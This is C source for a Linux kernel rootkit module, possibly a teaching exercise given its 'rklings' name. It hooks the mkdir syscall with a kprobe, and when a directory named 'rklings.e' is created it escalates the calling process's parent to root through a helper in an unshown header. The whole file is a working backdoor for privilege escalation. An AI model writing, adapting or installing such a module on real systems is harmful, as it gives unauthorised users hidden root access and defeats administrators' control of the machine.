#include <linux/module.h>
#include <linux/kprobes.h>
#include <linux/sched.h>
#include <linux/uaccess.h>
#include <asm/ptrace.h>
#include "creds.h"

static bool active = true;
module_param(active, bool, 0);

static int on_mkdir(struct kprobe *probe, struct pt_regs *regs)
{
	struct pt_regs *args = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	char name[128];

	if (strncpy_from_user(name, (const char __user *)args->di, sizeof(name)) <= 0)
		return 0;
	if (active && strcmp(name, "rklings.e") == 0)
		rk_escalate_pid(task_ppid_nr(current));
	return 0;
}

static struct kprobe probe = {
	.symbol_name = "__x64_sys_mkdir",
	.pre_handler = on_mkdir,
};

static int rk_init(void)
{
	pr_info("rklings: loaded, active=%d\n", active);
	return register_kprobe(&probe);
}

static void rk_exit(void)
{
	unregister_kprobe(&probe);
	pr_info("rklings: unloaded, active=%d\n", active);
}

module_init(rk_init);
module_exit(rk_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Gives root on rklings.e when active");
